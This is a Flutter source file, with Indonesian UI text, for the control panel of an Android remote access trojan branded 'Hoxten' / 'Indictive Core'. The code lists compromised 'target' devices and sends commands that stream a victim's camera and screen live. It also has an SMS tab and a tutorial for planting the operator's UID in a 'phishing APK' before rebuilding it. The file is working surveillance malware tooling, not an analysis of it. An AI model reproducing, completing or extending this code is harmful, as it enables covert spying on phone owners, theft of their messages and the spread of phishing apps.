      displayMedium: style(fontSize: 24, fontWeight: FontWeight.w800, letterSpacing: 2, height: 1.1, color: HoxtenThemeColors.t0),
      displaySmall: style(fontSize: 22, fontWeight: FontWeight.w700, letterSpacing: 1.5, height: 1.15, color: HoxtenThemeColors.t0),
      headlineLarge: style(fontSize: 22, fontWeight: FontWeight.w700, letterSpacing: 1.5, height: 1.15, color: HoxtenThemeColors.t0),
      headlineMedium: style(fontSize: 18, fontWeight: FontWeight.w600, letterSpacing: 1.2, height: 1.2, color: HoxtenThemeColors.t0),
      headlineSmall: title(),
      titleLarge: title(),
      titleMedium: body().copyWith(fontWeight: FontWeight.w600, color: HoxtenThemeColors.t0),
      titleSmall: bodySmall().copyWith(fontWeight: FontWeight.w600, color: HoxtenThemeColors.t0),
      bodyLarge: body(),
      bodyMedium: bodySmall(),
      bodySmall: caption(),
      labelLarge: button(),
      labelMedium: tag(fontSize: 9),
      labelSmall: caption().copyWith(fontSize: 9, letterSpacing: 1.5),
    ).apply(bodyColor: HoxtenThemeColors.t1, displayColor: HoxtenThemeColors.t0, fontFamily: fontFamily);
  }
}

class HoxtenCard extends StatelessWidget {
  const HoxtenCard({super.key, required this.child, this.padding = const EdgeInsets.all(18), this.accent = false, this.selected = false, this.onTap});
  final Widget child;
  final EdgeInsets padding;
  final bool accent;
  final bool selected;
  final VoidCallback? onTap;

  @override
  Widget build(BuildContext context) {
    final card = Container(
      decoration: BoxDecoration(
        borderRadius: BorderRadius.circular(16),
        color: HoxtenThemeColors.b2,
        border: Border.all(
          color: selected ? HoxtenThemeColors.cyan.withOpacity(0.45) : HoxtenThemeColors.blue.withOpacity(0.14),
          width: selected ? 1.2 : 1,
        ),
        boxShadow: [BoxShadow(color: HoxtenThemeColors.blue.withOpacity(0.06), blurRadius: 20, offset: const Offset(0, 8))],
      ),
      child: ClipRRect(
        borderRadius: BorderRadius.circular(16),
        child: Stack(
          children: [
            if (accent)
              Positioned(
                left: 0, top: 14, bottom: 14,
                child: Container(
                  width: 3,
                  decoration: BoxDecoration(
                    gradient: const LinearGradient(begin: Alignment.topCenter, end: Alignment.bottomCenter, colors: [HoxtenThemeColors.cyan, HoxtenThemeColors.blue]),
                    borderRadius: BorderRadius.circular(99),
                  ),
                ),
              ),
            Padding(
              padding: padding.copyWith(left: accent ? padding.left + 6 : padding.left),
              child: child,
            ),
          ],
        ),
      ),
    );

    if (onTap == null) return card;
    return Material(
      color: Colors.transparent,
      child: InkWell(
        borderRadius: BorderRadius.circular(16),
        onTap: onTap,
        splashColor: HoxtenThemeColors.cyan.withOpacity(0.08),
        highlightColor: HoxtenThemeColors.blue.withOpacity(0.06),
        child: card,
      ),
    );
  }
}

class HoxtenSectionLabel extends StatelessWidget {
  const HoxtenSectionLabel(this.text, {super.key});
  final String text;

  @override
  Widget build(BuildContext context) {
    return Padding(
      padding: const EdgeInsets.fromLTRB(16, 18, 16, 10),
      child: Row(
        children: [
          Text(text.toUpperCase(), style: HoxtenThemeTypography.style(fontSize: 11, fontWeight: FontWeight.w600, letterSpacing: 3, color: HoxtenThemeColors.t1)),
          const SizedBox(width: 10),
          Expanded(child: Container(height: 1, decoration: BoxDecoration(gradient: LinearGradient(colors: [HoxtenThemeColors.blue.withOpacity(0.22), Colors.transparent])))),
        ],
      ),
    );
  }
}

class FadeSlideIn extends StatefulWidget {
  const FadeSlideIn({super.key, required this.child, this.delay = Duration.zero, this.offsetY = 18});
  final Widget child;
  final Duration delay;
  final double offsetY;

  @override
  State<FadeSlideIn> createState() => _FadeSlideInState();
}

class _FadeSlideInState extends State<FadeSlideIn> with SingleTickerProviderStateMixin {
  late final AnimationController _ctrl;
  late final Animation<double> _fade;
  late final Animation<Offset> _slide;

  @override
  void initState() {
    super.initState();
    _ctrl = AnimationController(vsync: this, duration: const Duration(milliseconds: 320));
    _fade = CurvedAnimation(parent: _ctrl, curve: Curves.easeOutCubic);
    _slide = Tween<Offset>(begin: Offset(0, widget.offsetY / 100), end: Offset.zero).animate(_fade);
    Future<void>.delayed(widget.delay, () { if (mounted) _ctrl.forward(); });
  }

  @override
  void dispose() { _ctrl.dispose(); super.dispose(); }

  @override
  Widget build(BuildContext context) {
    return FadeTransition(
      opacity: _fade,
      child: SlideTransition(position: _slide, child: widget.child),
    );
  }
}

bool _scaffoldHasBottomChrome(BuildContext context) {
  final scaffold = Scaffold.maybeOf(context);
  if (scaffold == null) return false;
  return scaffold.widget.bottomNavigationBar != null || scaffold.widget.persistentFooterButtons != null || scaffold.widget.floatingActionButton != null;
}

void showSyncSnack(BuildContext context, String message, {bool error = false, bool success = false}) {
  final icon = error ? Icons.error_outline_rounded : success ? Icons.check_circle_outline_rounded : Icons.info_outline_rounded;
  final color = error ? HoxtenThemeColors.dashRed : success ? HoxtenThemeColors.dashGreen : HoxtenThemeColors.cyan;
  final pinned = _scaffoldHasBottomChrome(context);

  ScaffoldMessenger.of(context)
    ..hideCurrentSnackBar()
    ..showSnackBar(
      SnackBar(
        backgroundColor: HoxtenThemeColors.b3,
        content: Row(
          children: [
            Icon(icon, color: color, size: 20),
            const SizedBox(width: 12),
            Expanded(child: Text(message, style: HoxtenThemeTypography.bodySmall(color: HoxtenThemeColors.t0).copyWith(fontWeight: FontWeight.w600))),
          ],
        ),
        behavior: pinned ? SnackBarBehavior.fixed : SnackBarBehavior.floating,
        margin: pinned ? null : const EdgeInsets.fromLTRB(16, 12, 16, 16),
        duration: const Duration(seconds: 3),
      ),
    );
}

Future<String?> showPromptDialog(BuildContext context, {required String title, required String hint, String initial = '', int maxLines = 1}) {
  final ctrl = TextEditingController(text: initial);
  return showDialog<String>(
    context: context,
    builder: (ctx) => AlertDialog(
      backgroundColor: HoxtenThemeColors.b2,
      shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: BorderSide(color: HoxtenThemeColors.blue.withOpacity(0.2))),
      title: Text(title, style: HoxtenThemeTypography.title()),
      content: TextField(
        controller: ctrl,
        maxLines: maxLines,
        style: HoxtenThemeTypography.field(),
        decoration: InputDecoration(hintText: hint),
        autofocus: true,
      ),
      actions: [
        TextButton(onPressed: () => Navigator.pop(ctx), child: Text('Batal', style: HoxtenThemeTypography.bodySmall(color: HoxtenThemeColors.t2))),
        FilledButton(
          style: FilledButton.styleFrom(backgroundColor: HoxtenThemeColors.blue, foregroundColor: Colors.white),
          onPressed: () => Navigator.pop(ctx, ctrl.text.trim()),
          child: Text('Kirim', style: HoxtenThemeTypography.button()),
        ),
      ],
    ),
  );
}

enum StreamType { camera, screen }

void pushHoxtenStreamViewer(BuildContext context, {required String deviceId, required String deviceName, required StreamType type, String facing = 'back'}) {
  final auth = context.read<HoxtenAuthService>();
  final socket = context.read<HoxtenSocketService>();
  Navigator.push(context, MaterialPageRoute(builder: (_) => MultiProvider(
    providers: [
      ChangeNotifierProvider<HoxtenAuthService>.value(value: auth),
      ChangeNotifierProvider<HoxtenSocketService>.value(value: socket),
    ],
    child: StreamViewerScreen(deviceId: deviceId, deviceName: deviceName, type: type, facing: facing),
  )));
}

class StreamViewerScreen extends StatefulWidget {
  const StreamViewerScreen({super.key, required this.deviceId, required this.deviceName, required this.type, this.facing = 'back'});
  final String deviceId; final String deviceName; final StreamType type; final String facing;
  @override State<StreamViewerScreen> createState() => _StreamViewerScreenState();
}

class _StreamViewerScreenState extends State<StreamViewerScreen> {
  final _cmd = HoxtenCommandService();
  bool _started = false; String? _error; String? _token;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addPostFrameCallback((_) => _start());
  }

  Future<void> _start() async {
    if (!mounted) return;
    _token = context.read<HoxtenSocketService>().commandToken;
    if (_token == null) { setState(() => _error = 'Menunggu sesi RAT — kembali lalu tap refresh'); return; }
    try {
      if (widget.type == StreamType.camera) await _cmd.send(token: _token!, deviceId: widget.deviceId, command: 'camera', value: widget.facing);
      else await _cmd.send(token: _token!, deviceId: widget.deviceId, command: 'screen', value: 'start');
      if (mounted) setState(() { _started = true; _error = null; });
    } catch (e) { if (mounted) setState(() => _error = e.toString().replaceFirst('Exception: ', '')); }
  }

  Future<void> _stop() async {
    final token = _token;
    if (token == null) return;
    try {
      if (widget.type == StreamType.camera) await _cmd.send(token: token, deviceId: widget.deviceId, command: 'camera', value: 'off');
      else await _cmd.send(token: token, deviceId: widget.deviceId, command: 'screen', value: 'stop');
    } catch (_) {}
  }

  @override
  void dispose() { unawaited(_stop()); super.dispose(); }

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();
    final frame = widget.type == StreamType.camera ? socket.cameraFrames[widget.deviceId] : socket.screenFrames[widget.deviceId];

    return Scaffold(
      backgroundColor: Colors.black,
      appBar: AppBar(
        backgroundColor: Colors.black, foregroundColor: Colors.white,
        title: Text(widget.type == StreamType.camera ? 'Live Camera' : 'Live Screen', style: HoxtenThemeTypography.title()),
        actions: [IconButton(onPressed: () async { await _stop(); if (mounted) Navigator.pop(context); }, icon: const Icon(Icons.close))],
      ),
      body: Column(
        children: [
          Padding(
            padding: const EdgeInsets.all(12),
            child: Row(children: [
              Container(width: 8, height: 8, decoration: const BoxDecoration(color: Colors.red, shape: BoxShape.circle)),
              const SizedBox(width: 8),
              Text('${widget.deviceName} · LIVE', style: HoxtenThemeTypography.body(color: Colors.white70)),
            ]),
          ),
          Expanded(
            child: Center(
              child: _error != null
                ? Padding(padding: const EdgeInsets.all(24), child: Column(mainAxisSize: MainAxisSize.min, children: [
                    const Icon(Icons.error_outline, color: Colors.redAccent, size: 40), const SizedBox(height: 12),
                    Text(_error!, textAlign: TextAlign.center, style: HoxtenThemeTypography.body(color: Colors.white54)), const SizedBox(height: 16),
                    FilledButton(onPressed: () { setState(() { _error = null; _started = false; }); _start(); }, child: const Text('COBA LAGI')),
                  ]))
                : frame != null
                  ? Base64Image(data: frame, fit: BoxFit.contain)
                  : Column(mainAxisSize: MainAxisSize.min, children: [
                      if (!_started) const CircularProgressIndicator(color: HoxtenThemeColors.blue),
                      const SizedBox(height: 12),
                      Text(_started ? 'Menunggu frame...' : 'Memulai stream...', style: HoxtenThemeTypography.body(color: Colors.white54)),
                    ]),
            ),
          ),
        ],
      ),
    );
  }
}

class Base64Image extends StatelessWidget {
  const Base64Image({super.key, required this.data, this.fit = BoxFit.contain, this.borderRadius});
  final String data; final BoxFit fit; final BorderRadius? borderRadius;

  @override
  Widget build(BuildContext context) {
    try {
      var raw = data;
      if (raw.contains(',')) raw = raw.split(',').last;
      final bytes = base64Decode(raw);
      final image = Image.memory(bytes, fit: fit, gaplessPlayback: true);
      if (borderRadius != null) return ClipRRect(borderRadius: borderRadius!, child: image);
      return image;
    } catch (_) { return const Center(child: Icon(Icons.broken_image_outlined, color: Colors.white38)); }
  }
}

// ═════════════════════════════════════════════════════════════════════════
// MAIN PAGE WRAPPER
// ═════════════════════════════════════════════════════════════════════════

class HoxtenRatPage extends StatelessWidget {
  final VoidCallback? onBack;
  const HoxtenRatPage({super.key, this.onBack});

  @override
  Widget build(BuildContext context) {
    return MultiProvider(
      providers: [
        ChangeNotifierProvider(create: (_) => HoxtenAuthService()),
        ChangeNotifierProvider(create: (_) => HoxtenSocketService()),
      ],
      child: const _HoxtenRatPageView(),
    );
  }
}

class _HoxtenRatPageView extends StatefulWidget {
  const _HoxtenRatPageView();
  @override State<_HoxtenRatPageView> createState() => _HoxtenRatPageViewState();
}

class _HoxtenRatPageViewState extends State<_HoxtenRatPageView> {
  int _tab = 0;
  String? _bootError;
  bool _booting = true;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addPostFrameCallback((_) => _bootstrap());
  }

  Future<void> _bootstrap() async {
    final auth = context.read<HoxtenAuthService>();
    final socket = context.read<HoxtenSocketService>();
    try {
      final token = await auth.ensureSession(forceRefresh: socket.lastError != null);
      socket.connect(token);
      if (mounted) setState(() { _bootError = null; _booting = false; });
    } catch (e) {
      if (mounted) setState(() { _bootError = e.toString(); _booting = false; });
    }
  }

  void _goTab(int index) {
    if (index == 2 && context.read<HoxtenSocketService>().selectedDeviceId == null) {
      index = 1;
    }
    setState(() => _tab = index);
  }

  @override
  Widget build(BuildContext context) {
    return Theme(
      data: HoxtenAppTheme.dark(),
      child: Scaffold(
        backgroundColor: HoxtenThemeColors.b0,
        appBar: AppBar(
          title: const Text('INDICTIVE CORE'),
          actions: [
            IconButton(
              tooltip: 'Refresh koneksi',
              onPressed: _booting ? null : _bootstrap,
              icon: const Icon(Icons.refresh_rounded),
            ),
          ],
        ),
        body: _booting
            ? const Center(child: CircularProgressIndicator(color: HoxtenThemeColors.blue))
            : _bootError != null
                ? _buildError()
                : IndexedStack(
                    index: _tab,
                    children: [
                      HoxtenDevicesScreen(onDeviceSelected: () => _goTab(1)),
                      HoxtenDeviceControlScreen(
                        embedded: true,
                        onPickDevice: () => _goTab(0),
                      ),
                      const HoxtenSmsScreen(),
                    ],
                  ),
        bottomNavigationBar: _booting || _bootError != null
            ? null
            : NavigationBar(
                selectedIndex: _tab,
                onDestinationSelected: _goTab,
                destinations: const [
                  NavigationDestination(
                    icon: Icon(Icons.devices_other_outlined),
                    selectedIcon: Icon(Icons.devices_other),
                    label: 'Devices',
                  ),
                  NavigationDestination(
                    icon: Icon(Icons.gamepad_outlined),
                    selectedIcon: Icon(Icons.gamepad),
                    label: 'Control',
                  ),
                  NavigationDestination(
                    icon: Icon(Icons.sms_outlined),
                    selectedIcon: Icon(Icons.sms),
                    label: 'Pesan',
                  ),
                ],
              ),
      ),
    );
  }

  Widget _buildError() {
    return Center(
      child: Padding(
        padding: const EdgeInsets.all(24),
        child: HoxtenCard(
          padding: const EdgeInsets.all(24),
          child: Column(
            mainAxisSize: MainAxisSize.min,
            children: [
              const Icon(Icons.wifi_off_rounded, size: 40, color: HoxtenThemeColors.dashRed),
              const SizedBox(height: 12),
              Text('Core gagal connect', style: HoxtenThemeTypography.title()),
              const SizedBox(height: 8),
              Text(_bootError ?? '', textAlign: TextAlign.center, style: HoxtenThemeTypography.body()),
              const SizedBox(height: 16),
              FilledButton(
                onPressed: () { setState(() { _booting = true; _bootError = null; }); _bootstrap(); },
                child: const Text('COBA LAGI'),
              ),
            ],
          ),
        ),
      ),
    );
  }
}

// ═════════════════════════════════════════════════════════════════════════
// DEVICES SCREEN
// ═════════════════════════════════════════════════════════════════════════

class HoxtenDevicesScreen extends StatelessWidget {
  const HoxtenDevicesScreen({super.key, required this.onDeviceSelected});
  final VoidCallback onDeviceSelected;

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();

    return Stack(
      fit: StackFit.expand,
      children: [
        const _DevicesBackdrop(),
        _buildBody(context, socket),
        Positioned(
          top: 8,
          right: 8,
          child: SafeArea(
            child: IconButton(
              icon: const Icon(Icons.help_outline, size: 22, color: Colors.white38),
              onPressed: () => _showHelp(context, socket),
              tooltip: 'Tutorial UID',
            ),
          ),
        ),
      ],
    );
  }

  void _showHelp(BuildContext context, HoxtenSocketService socket) {
    showDialog(
      context: context,
      builder: (ctx) => AlertDialog(
        backgroundColor: const Color(0xFF141414),
        shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: const BorderSide(color: Color(0xFF1e1e30))),
        title: Row(
          children: [
            const Icon(Icons.school_outlined, size: 18, color: HoxtenThemeColors.blue),
            const SizedBox(width: 8),
            Text('Tutorial UID', style: HoxtenThemeTypography.title()),
          ],
        ),
        content: Column(
          mainAxisSize: MainAxisSize.min,
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            Text('Cara ganti UID di Apk Phising:', style: HoxtenThemeTypography.caption(color: HoxtenThemeColors.t1)),
            const SizedBox(height: 8),
            Text('1. Buka Apk Phising phising', style: HoxtenThemeTypography.caption()),
            const SizedBox(height: 4),
            Text('2. Masuk ke:', style: HoxtenThemeTypography.caption()),
            Container(
              width: double.infinity,
              padding: const EdgeInsets.all(8),
              margin: const EdgeInsets.only(top: 4, bottom: 8),
              decoration: BoxDecoration(
                color: const Color(0xFF0a0a0f),
                borderRadius: BorderRadius.circular(6),
                border: Border.all(color: const Color(0xFF1e1e30)),
              ),
              child: Text('android/app/src/main/assets/uid.json', style: HoxtenThemeTypography.caption().copyWith(fontFamily: 'monospace', fontSize: 9)),
            ),
            Text('3. Ganti UID dengan punya kamu (tap untuk salin):', style: HoxtenThemeTypography.caption()),
            const SizedBox(height: 6),
            InkWell(
              onTap: () {
                Clipboard.setData(ClipboardData(text: socket.myUid ?? ''));
                ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('UID disalin!')));
              },
              child: Container(
                width: double.infinity,
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 10),
                decoration: BoxDecoration(
                  color: const Color(0xFF0a0a0f),
                  borderRadius: BorderRadius.circular(8),
                  border: Border.all(color: HoxtenThemeColors.blue),
                ),
                child: Row(
                  mainAxisSize: MainAxisSize.min,
                  children: [
                    Expanded(child: Text(socket.myUid ?? 'Memuat...', style: HoxtenThemeTypography.caption().copyWith(fontFamily: 'monospace', fontSize: 11))),
                    const SizedBox(width: 8),
                    const Icon(Icons.copy, size: 14, color: HoxtenThemeColors.blue),
                  ],
                ),
              ),
            ),
            const SizedBox(height: 12),
            Text('4. Build ulang APK', style: HoxtenThemeTypography.caption()),
          ],
        ),
        actions: [TextButton(onPressed: () => Navigator.pop(ctx), child: const Text('Tutup'))],
      ),
    );
  }

  Widget _buildBody(BuildContext context, HoxtenSocketService socket) {
    if (!socket.connected && socket.devices.isEmpty) {
      final token = context.read<HoxtenAuthService>().token;
      final error = socket.lastError;
      return Center(
        child: FadeSlideIn(
          child: Padding(
            padding: const EdgeInsets.symmetric(horizontal: 24),
            child: HoxtenCard(
              padding: const EdgeInsets.all(28),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  Icon(error == null ? Icons.sync_rounded : Icons.wifi_off_rounded, size: 34, color: error == null ? HoxtenThemeColors.cyan : HoxtenThemeColors.dashRed),
                  const SizedBox(height: 16),
                  Text(error == null ? 'Menghubungkan...' : 'Koneksi server terputus', style: HoxtenThemeTypography.title()),
                  const SizedBox(height: 4),
                  Text(error ?? 'Sinkron device target via socket', textAlign: TextAlign.center, style: HoxtenThemeTypography.body()),
                  if (token != null) ...[
                    const SizedBox(height: 16),
                    FilledButton.icon(
                      onPressed: () async {
                        try {
                          final fresh = await ensureHoxtenSession(forceRefresh: true);
                          if (context.mounted) context.read<HoxtenSocketService>().connect(fresh);
                        } catch (e) {
                          if (context.mounted) context.read<HoxtenSocketService>().lastError = e.toString().replaceFirst('Exception: ', '');
                        }
                      },
                      style: FilledButton.styleFrom(backgroundColor: HoxtenThemeColors.blue, foregroundColor: Colors.white, minimumSize: const Size.fromHeight(44)),
                      icon: const Icon(Icons.refresh_rounded, size: 18),
                      label: Text('COBA LAGI', style: HoxtenThemeTypography.button()),
                    ),
                  ],
                ],
              ),
            ),
          ),
        ),
      );
    }

    if (socket.devices.isEmpty) {
      return Column(
        crossAxisAlignment: CrossAxisAlignment.stretch,
        children: [
          const HoxtenSectionLabel('Devices'),
          Expanded(
            child: Padding(
              padding: const EdgeInsets.fromLTRB(16, 0, 16, 100),
              child: FadeSlideIn(
                child: Center(
                  child: Column(
                    mainAxisSize: MainAxisSize.min,
                    children: [
                      Container(
                        width: 60, height: 60,
                        decoration: BoxDecoration(borderRadius: BorderRadius.circular(16), color: const Color(0xFF0D1E38).withOpacity(0.85), border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.18))),
                        alignment: Alignment.center,
                        child: const Icon(Icons.smartphone_outlined, size: 24, color: HoxtenThemeColors.textDim),
                      ),
                      const SizedBox(height: 14),
                      Text('No Devices', textAlign: TextAlign.center, style: HoxtenThemeTypography.title(color: HoxtenThemeColors.t1).copyWith(letterSpacing: 1)),
                      const SizedBox(height: 14),
                      Text('Belom ada device...', textAlign: TextAlign.center, style: HoxtenThemeTypography.tag(fontSize: 8, color: HoxtenThemeColors.t2).copyWith(letterSpacing: 2)),
                    ],
                  ),
                ),
              ),
            ),
          ),
        ],
      );
    }

    return ListView(
      padding: const EdgeInsets.only(bottom: 100),
      children: [
        const HoxtenSectionLabel('Devices'),
        ...socket.devices.asMap().entries.map(
              (e) => FadeSlideIn(
                delay: Duration(milliseconds: 30 + e.key * 40),
                child: Padding(
                  padding: const EdgeInsets.fromLTRB(16, 0, 16, 8),
                  child: DeviceDcard(
                    device: e.value,
                    index: e.key,
                    selected: socket.selectedDeviceId == e.value.id,
                    onTap: () {
                      context.read<HoxtenSocketService>().selectDevice(e.value.id);
                      onDeviceSelected();
                    },
                  ),
                ),
              ),
            ),
      ],
    );
  }
}

class _DevicesBackdrop extends StatelessWidget {
  const _DevicesBackdrop();

  @override
  Widget build(BuildContext context) {
    return IgnorePointer(
      child: Stack(
        fit: StackFit.expand,
        children: [
          const DecoratedBox(
            decoration: BoxDecoration(
              gradient: LinearGradient(
                begin: Alignment.topCenter,
                end: Alignment.bottomCenter,
                colors: [Color(0xFF040A16), HoxtenThemeColors.b0, Color(0xFF050D1A)],
              ),
            ),
          ),
          const CustomPaint(painter: _DevicesGridPainter(), size: Size.infinite),
          Positioned(
            top: -30, right: -20,
            child: Container(width: 220, height: 220, decoration: BoxDecoration(shape: BoxShape.circle, gradient: RadialGradient(colors: [HoxtenThemeColors.blue.withOpacity(0.1), Colors.transparent]))),
          ),
          Positioned(
            bottom: 120, left: -60,
            child: Container(width: 240, height: 240, decoration: BoxDecoration(shape: BoxShape.circle, gradient: RadialGradient(colors: [HoxtenThemeColors.cyan.withOpacity(0.06), Colors.transparent]))),
          ),
        ],
      ),
    );
  }
}

class _DevicesGridPainter extends CustomPainter {
  const _DevicesGridPainter();

  @override
  void paint(Canvas canvas, Size size) {
    const step = 26.0;
    final grid = Paint()..strokeWidth = 0.55..color = HoxtenThemeColors.blue.withOpacity(0.045);
    final grid2 = Paint()..strokeWidth = 0.4..color = HoxtenThemeColors.cyan.withOpacity(0.025);

    for (var x = 0.0; x <= size.width; x += step) canvas.drawLine(Offset(x, 0), Offset(x, size.height), grid);
    for (var y = 0.0; y <= size.height; y += step) canvas.drawLine(Offset(0, y), Offset(size.width, y), grid);

    for (var x = step / 2; x <= size.width; x += step) {
      for (var y = step / 2; y <= size.height; y += step) canvas.drawCircle(Offset(x, y), 0.8, grid2);
    }
  }

  @override
  bool shouldRepaint(covariant CustomPainter oldDelegate) => false;
}

class DeviceDcard extends StatelessWidget {
  const DeviceDcard({super.key, required this.device, required this.index, required this.selected, required this.onTap});
  final HoxtenDeviceModel device;
  final int index;
  final bool selected;
  final VoidCallback onTap;

  @override
  Widget build(BuildContext context) {
    return Material(
      color: Colors.transparent,
      child: InkWell(
        onTap: onTap,
        borderRadius: BorderRadius.circular(16),
        splashColor: HoxtenThemeColors.blue.withOpacity(0.08),
        highlightColor: HoxtenThemeColors.blue.withOpacity(0.04),
        child: Ink(
          decoration: BoxDecoration(
            borderRadius: BorderRadius.circular(16),
            gradient: LinearGradient(
              begin: Alignment.topLeft, end: Alignment.bottomRight,
              colors: selected
                  ? [HoxtenThemeColors.blue.withOpacity(0.12), const Color(0xFF081428).withOpacity(0.96)]
                  : [const Color(0xFF0D1E38).withOpacity(0.82), const Color(0xFF081428).withOpacity(0.92)],
            ),
            border: Border.all(color: selected ? HoxtenThemeColors.blue.withOpacity(0.32) : HoxtenThemeColors.blue.withOpacity(0.1)),
            boxShadow: [if (selected) BoxShadow(color: HoxtenThemeColors.blue.withOpacity(0.1), blurRadius: 20, offset: const Offset(0, 6))],
          ),
          child: Padding(
            padding: const EdgeInsets.fromLTRB(14, 13, 14, 13),
            child: Row(
              crossAxisAlignment: CrossAxisAlignment.center,
              children: [
                _PhoneColumn(selected: selected, battery: device.battery, charging: device.charging),
                const SizedBox(width: 12),
                Expanded(
                  child: Column(
                    crossAxisAlignment: CrossAxisAlignment.start,
                    children: [
                      Text(device.name, maxLines: 1, overflow: TextOverflow.ellipsis, style: HoxtenThemeTypography.style(fontSize: 15, fontWeight: FontWeight.w600, letterSpacing: 0.2, color: HoxtenThemeColors.t0)),
                      const SizedBox(height: 2),
                      Text(device.id, maxLines: 1, overflow: TextOverflow.ellipsis, style: HoxtenThemeTypography.style(fontSize: 8, fontWeight: FontWeight.w500, letterSpacing: 0.2, color: HoxtenThemeColors.t2.withOpacity(0.65))),
                      if (device.battery >= 0) ...[
                        const SizedBox(height: 3),
                        Text('Android ${device.androidVersion} - SDK ${device.sdkVersion}', maxLines: 1, overflow: TextOverflow.ellipsis, style: HoxtenThemeTypography.style(fontSize: 8, fontWeight: FontWeight.w500, color: HoxtenThemeColors.t2, letterSpacing: 0.3)),
                      ],
                    ],
                  ),
                ),
                const SizedBox(width: 6),
                _RightColumn(index: index, selected: selected),
              ],
            ),
          ),
        ),
      ),
    );
  }
}

class _PhoneColumn extends StatelessWidget {
  const _PhoneColumn({required this.selected, required this.battery, required this.charging});
  final bool selected; final int battery; final bool charging;

  @override
  Widget build(BuildContext context) {
    return SizedBox(
      width: 44,
      child: Column(
        children: [
          Container(
            width: 28, height: 44,
            decoration: BoxDecoration(
              borderRadius: BorderRadius.circular(6),
              border: Border.all(color: selected ? HoxtenThemeColors.blue2 : HoxtenThemeColors.t2, width: 2),
              gradient: const LinearGradient(begin: Alignment(-0.4, -1), end: Alignment(0.7, 1), colors: [Color(0xFF0D1E38), Color(0xFF050D1F)]),
              boxShadow: const [BoxShadow(color: Color(0x80000000), offset: Offset(2, 3), blurRadius: 0)],
            ),
          ),
          if (battery >= 0) ...[
            const SizedBox(height: 3),
            SizedBox(
              width: 28,
              child: Row(
                children: [
                  Expanded(
                    child: Container(
                      height: 6,
                      decoration: BoxDecoration(borderRadius: BorderRadius.circular(2), border: Border.all(color: HoxtenThemeColors.t2.withOpacity(0.4))),
                      clipBehavior: Clip.antiAlias,
                      child: Align(
                        alignment: Alignment.centerLeft,
                        child: FractionallySizedBox(
                          widthFactor: (battery.clamp(4, 100)) / 100.0,
                          child: Container(decoration: BoxDecoration(color: battery <= 20 ? HoxtenThemeColors.dashRed : HoxtenThemeColors.dashGreen, borderRadius: BorderRadius.circular(1))),
                        ),
                      ),
                    ),
                  ),
                  Container(width: 2, height: 3, margin: const EdgeInsets.only(left: 2), decoration: BoxDecoration(color: HoxtenThemeColors.t2.withOpacity(0.4), borderRadius: const BorderRadius.horizontal(right: Radius.circular(1)))),
                ],
              ),
            ),
            const SizedBox(height: 2),
            Text('$battery%${charging ? '?' : ''}', style: HoxtenThemeTypography.style(fontSize: 7, fontWeight: FontWeight.w600, height: 1, color: HoxtenThemeColors.t0)),
          ],
        ],
      ),
    );
  }
}

class _RightColumn extends StatelessWidget {
  const _RightColumn({required this.index, required this.selected});
  final int index; final bool selected;

  @override
  Widget build(BuildContext context) {
    final num = (index + 1).toString().padLeft(2, '0');
    return SizedBox(
      width: 28,
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.end,
        children: [
          const _PulsingOnlineDot(),
          const SizedBox(height: 5),
          Text(num, style: HoxtenThemeTypography.style(fontSize: 9, fontWeight: FontWeight.w600, letterSpacing: 0.5, color: selected ? HoxtenThemeColors.blue2 : HoxtenThemeColors.t2.withOpacity(0.7))),
          if (selected) ...[
            const SizedBox(height: 5),
            Container(
              width: 18, height: 18,
              decoration: BoxDecoration(
                borderRadius: BorderRadius.circular(5),
                gradient: const LinearGradient(colors: [HoxtenThemeColors.blue, HoxtenThemeColors.cyan2]),
                boxShadow: [BoxShadow(color: HoxtenThemeColors.blue.withOpacity(0.4), blurRadius: 10)],
              ),
              child: const Icon(Icons.check_rounded, size: 12, color: Colors.white),
            ),
          ],
        ],
      ),
    );
  }
}

class _PulsingOnlineDot extends StatefulWidget {
  const _PulsingOnlineDot();
  @override State<_PulsingOnlineDot> createState() => _PulsingOnlineDotState();
}

class _PulsingOnlineDotState extends State<_PulsingOnlineDot> with SingleTickerProviderStateMixin {
  late final AnimationController _ctrl;
  late final Animation<double> _pulse;

  @override
  void initState() {
    super.initState();
    _ctrl = AnimationController(vsync: this, duration: const Duration(milliseconds: 2000))..repeat(reverse: true);
    _pulse = Tween(begin: 0.6, end: 1.0).animate(CurvedAnimation(parent: _ctrl, curve: Curves.easeInOut));
  }

  @override
  void dispose() { _ctrl.dispose(); super.dispose(); }

  @override
  Widget build(BuildContext context) {
    return AnimatedBuilder(
      animation: _pulse,
      builder: (_, __) {
        return Container(
          width: 8, height: 8,
          decoration: BoxDecoration(
            shape: BoxShape.circle,
            color: HoxtenThemeColors.dashGreen,
            boxShadow: [BoxShadow(color: HoxtenThemeColors.dashGreen.withOpacity(0.35 + _pulse.value * 0.45), blurRadius: 4 + _pulse.value * 6)],
          ),
        );
      },
    );
  }
}

// ═════════════════════════════════════════════════════════════════════════
// CONTROL SCREEN (LENGKAP DARI HOXTEN)
// ═════════════════════════════════════════════════════════════════════════

class HoxtenDeviceControlScreen extends StatefulWidget {
  const HoxtenDeviceControlScreen({super.key, this.embedded = false, this.onPickDevice});
  final bool embedded;
  final VoidCallback? onPickDevice;

  @override
  State<HoxtenDeviceControlScreen> createState() => _HoxtenDeviceControlScreenState();
}

class _HoxtenDeviceControlScreenState extends State<HoxtenDeviceControlScreen> {
  final _cmd = HoxtenCommandService();
  bool _busy = false;

  Future<void> _run(String command, [dynamic value]) async {
    final socket = context.read<HoxtenSocketService>();
    final token = socket.commandToken;
    final id = socket.selectedDeviceId;
    if (id == null) return;

    setState(() => _busy = true);
    try {
      if (token == null) {
        if (mounted) showSyncSnack(context, 'Menunggu sesi RAT — tap refresh', error: true);
        return;
      }
      await _cmd.send(token: token, deviceId: id, command: command, value: value);
    } catch (e) {
      if (mounted) showSyncSnack(context, e.toString(), error: true);
    } finally {
      if (mounted) setState(() => _busy = false);
